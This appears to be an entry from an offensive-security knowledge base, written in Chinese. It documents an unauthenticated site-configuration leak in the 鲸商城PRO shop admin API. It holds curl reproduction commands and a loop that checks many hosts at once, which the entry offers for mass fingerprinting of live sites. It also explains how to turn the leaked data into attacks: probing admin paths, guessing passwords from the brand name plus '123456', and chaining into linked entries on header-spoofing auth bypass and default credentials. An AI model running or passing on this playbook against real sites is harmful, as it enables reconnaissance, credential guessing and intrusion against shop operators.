# 鲸商城PRO /index.php/adminApi/System/config 免鉴权站点配置读取

## 复现（两次请求即可确认，含跨实例对照）

```bash
# 1) 单实例定性 — 零 Cookie / 零 Token / 零 XFH
curl -s -k --noproxy '*' --max-time 20 -w '\n[%{http_code} %{size_download}B]\n' \
  "https://<HOST>/index.php/adminApi/System/config"
```

命中响应（结构，实测定性用；字段值先脱敏为占位）：

```json
{
  "code": 200,
  "msg": "success",
  "time": 1794585873,
  "data": {
    "website": {
      "title": "<站点标题>",
      "app_name": "<品牌名>",
      "logo": "https://<HOST>/upload/<hash>.jpeg",
      "favicon": "/static/images/soft_logo.ico",
      "description": "专注数字产品虚拟电商行业……私有化部署并可提供源代码交付。",
      "keywords": "虚拟电商,社交电商,知识付费,小程序,数字化转型,卡券权益,CPS推广,数字产品销售系统",
      "site_status": 1,
      "site_open": 1,
      "site_close_tip": "站点维护中",
      "copy_right": "<运营方公司名>",
      "icp_number": "<省ICP备编号>",
      "ga_number": "<公网安备编号>",
      "tongji": "",
      "icp_cert": "<增值电信/EDI 许可证编号>"
    },
    "system": {
      "menu": [
        {"id": 202, "pid": 200, "type": "C", "name": "ComplaintList", "icon": "file-list-2-line",
         "sort": 0, "title": "投诉管理", "path": "complaint/list",
         "component": "@/views/manage/order/complaint/index", "hidden": 0, "in_menu": true},
        {"id": 201, "pid": 200, "type": "C", "name": "OrderList", "path": "order/list",
         "component": "@/views/manage/order/list/index"},
        {"id": 190, "pid": 189, "type": "C", "name": "SettingChannelPay", "path": "pay",
         "component": "@/views/setting/channel/pay/index"},
        {"id": 224, "pid": 208, "type": "C", "name": "FinanceCash", "path": "cash",
         "component": "@/views/manage/finance/cash/index"},
        {"id": 238, "pid": 210, "type": "C", "name": "StatisticsCash", "path": "platform",
         "component": "@/views/manage/statistics/cash/index"}
      ]
    },
    "js": []
  }
}
```

实测体积：单一菜单实例 1348B；5 条菜单实例 2557B（不同实例配置量不同，不要按体积卡判据，按 `code==200 && data.website.title` 判）。

## 判据

1. HTTP 200 + `Content-Type: application/json`；
2. `code == 200` 且 `data.website` 存在、`data.website.title` 非空；
3. `data.system.menu` 为数组（可为空数组，不影响成立）。

反面：`text/html` + ~2.3KB 的 ThinkPHP「File Not Found」页 = 路径/前缀不对或不是该产品；
`{"code":500,"msg":"系统未授权或已过期"}` = 该版本此动作不在后台路径门白名单内。

## 字段价值（不是"只是标题"）

| 字段 | 用途 |
|---|---|
| `copy_right` | 运营方公司名 → 同主体资产归因 |
| `icp_number` / `icp_cert` / `ga_number` | 备案与增值电信/EDI 资质号，可用于工商/备案侧关联与资产定界 |
| `logo` / `favicon` | 常落在 `upload/` 或独立 CDN/子域（如 `buys.<主域>`），可扩出未暴露在同域的子站 |
| `system.menu[].path` | 后台接口路径清单，直接拿去逐个探测（如 `setting/channel/pay`、`finance/cash`、`statistics/cash`） |
| `title` / `app_name` | 品牌词根，用于口令派生（品牌名+数字/年份/123456） |

不含：数据库连接、支付密钥、短信 AK/SK、管理员账号。所以严重度定 low，定位是"侦察/前置"而非直接接管。

## 跨实例对照（本产品族的一次性判活手段）

```bash
for D in <HOST1> <HOST2> <HOST3>; do
  printf '%-24s ' "$D"
  curl -s -k --noproxy '*' --max-time 20 "https://$D/index.php/adminApi/System/config" \
   | python3 -c 'import sys,json
try:
    d=json.load(sys.stdin)["data"]["website"]; print("HIT", d.get("title"), "|", d.get("copy_right"), "|", d.get("icp_number"))
except Exception: print("miss")'
done
```

同一接口、同一响应结构在多个不同运营方实例上全部 200，说明是产品级缺陷而非单站配置疏漏，批量刷同款站时可直接当指纹接口用。

## 与库内相邻条目的关系（别重复造）

- `jingmallpro-adminapi-xfh-bypass-admin-path-gate`（kb 1144，auth-bypass）：讲的是 `manage.User/list` 等**非白名单**动作被 85B 路径门挡住、需伪造 `X-Forwarded-Host` 才能进入鉴权中间件。本条讲的是**本来就免登录**的白名单动作 `System/config`，**不需要任何头**即可直接读配置。两者根因不同：一个破入口隐藏，一个动作用户无鉴权。
- `jingmallpro-plugin-admin-api-readonly-unauth`（kb 612）：插件路由 `/plugin/<Plugin>/Admin|Api/*` 免登录，读的是插件配置与公告；本条是核心后台 `adminApi` 的 System 控制器。
- 取得的口令素材接 `jingmallpro-adminapi-auth-login-default-admin-123456-safecod`（kb 1235）/ `...-login-lock-account-scoped-xff-rotation`（kb 1236）里对登录锁与默认口令的判型。